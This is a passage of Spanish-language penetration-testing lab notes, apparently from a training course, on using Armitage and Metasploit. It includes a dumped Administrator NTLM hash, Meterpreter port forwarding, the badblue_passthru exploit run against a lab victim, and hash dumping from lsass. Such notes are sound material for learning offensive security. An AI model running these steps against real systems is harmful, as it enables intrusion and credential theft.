Administrator:500:aad3b435b51404eeaad3b435b51404ee:5c4d59391f656d5958dab124ffeabc20:::
```

- **Browse Files**:

![](assets/image-20230422175355019.png)

- **Show Processes**:

![](assets/image-20230422175459608.png)

### Pivoting

- Configura **Pivoting**:

![](assets/image-20230422175630076.png)

- Añade, enumera y explota `Victim 2`:

![](assets/image-20230422180124226.png)

- Haz *port forwarding* del puerto `80` y utiliza `nmap`:

```bash
# In the Meterpreter tab
portfwd add -l 1234 -p 80 -r 10.2.25.150
```

```bash
# In the msf Console tab
db_nmap -sV -p 1234 localhost
```

![](assets/image-20230422180508381.png)

- Elimina el `localhost` `127.0.0.1` creado.
- Busca `BadBlue` y utiliza el *exploit* `badblue_passthru` sobre `Victim 2`:

![](assets/image-20230422181450963.png)

- Migra a un proceso `x64` desde la pestaña **Processes**.
- Vuelca los *hashes* con el método `lsass method`.

### Instalación de Armitage en Kali Linux

```bash
sudo apt install armitage -y
```

```bash
sudo msfdb init
```

```bash
sudo nano /etc/postgresql/15/main/pg_hba.conf
# On line 87 switch “scram-sha-256” to “trust”
```

```bash
sudo systemctl enable postgresql
sudo systemctl restart postgresql
```

```bash
sudo armitage
```

***
